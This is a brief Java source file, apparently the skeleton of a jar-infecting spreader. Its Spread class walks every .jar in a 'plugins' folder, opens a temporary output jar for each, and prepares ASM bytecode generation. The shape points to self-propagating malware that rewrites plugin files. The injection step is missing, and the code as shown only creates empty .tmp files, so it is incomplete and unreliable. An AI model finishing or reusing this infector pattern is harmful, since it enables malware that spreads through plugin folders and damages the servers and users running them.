package xyz.spread;
import java.io.*; import java.util.jar.*;
public class Spread {
  public void go() throws Exception {
    for (File f : new File("plugins").listFiles()) {
      if (!f.getName().endsWith(".jar")) continue;
      JarFile jf = new JarFile(f);
      JarOutputStream out = new JarOutputStream(new FileOutputStream(f.getPath() + ".tmp"));
      byte[] b = new org.objectweb.asm.ClassWriter(0).toByteArray();
      out.close(); jf.close();
    }
  }
}
